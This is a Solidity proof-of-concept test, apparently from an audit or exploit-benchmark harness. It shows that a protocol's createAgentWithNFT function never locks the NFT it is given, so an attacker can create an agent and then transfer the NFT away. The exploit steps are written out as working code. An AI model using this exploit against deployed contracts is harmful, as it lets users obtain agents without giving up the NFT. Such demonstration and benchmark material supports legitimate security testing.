// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_207_L10_r2 {
    mapping(uint256 => address) private _owners;
    function mint(address to, uint256 tokenId) public { _owners[tokenId] = to; }
    function ownerOf(uint256 tokenId) public view returns (address) { return _owners[tokenId]; }
    function transferFrom(address from, address to, uint256 tokenId) public {
        require(_owners[tokenId] == from, "not owner");
        _owners[tokenId] = to;
    }
}

contract Exploit_207_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Deploy an NFT contract and give the attacker an NFT
        SimpleNFT_207_L10_r2 nft = new SimpleNFT_207_L10_r2();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        // Attacker creates an agent using the NFT
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "proposal", address(0), "url", 1);

        // The protocol never pulled or locked the NFT: attacker still owns it
        assertEq(nft.ownerOf(1), attacker, "NFT should still be owned by attacker");

        // Attacker can transfer the NFT away while keeping the created agent
        vm.prank(attacker);
        nft.transferFrom(attacker, address(0xBEEF), 1);
        assertEq(nft.ownerOf(1), address(0xBEEF), "NFT transferred");
    }
}
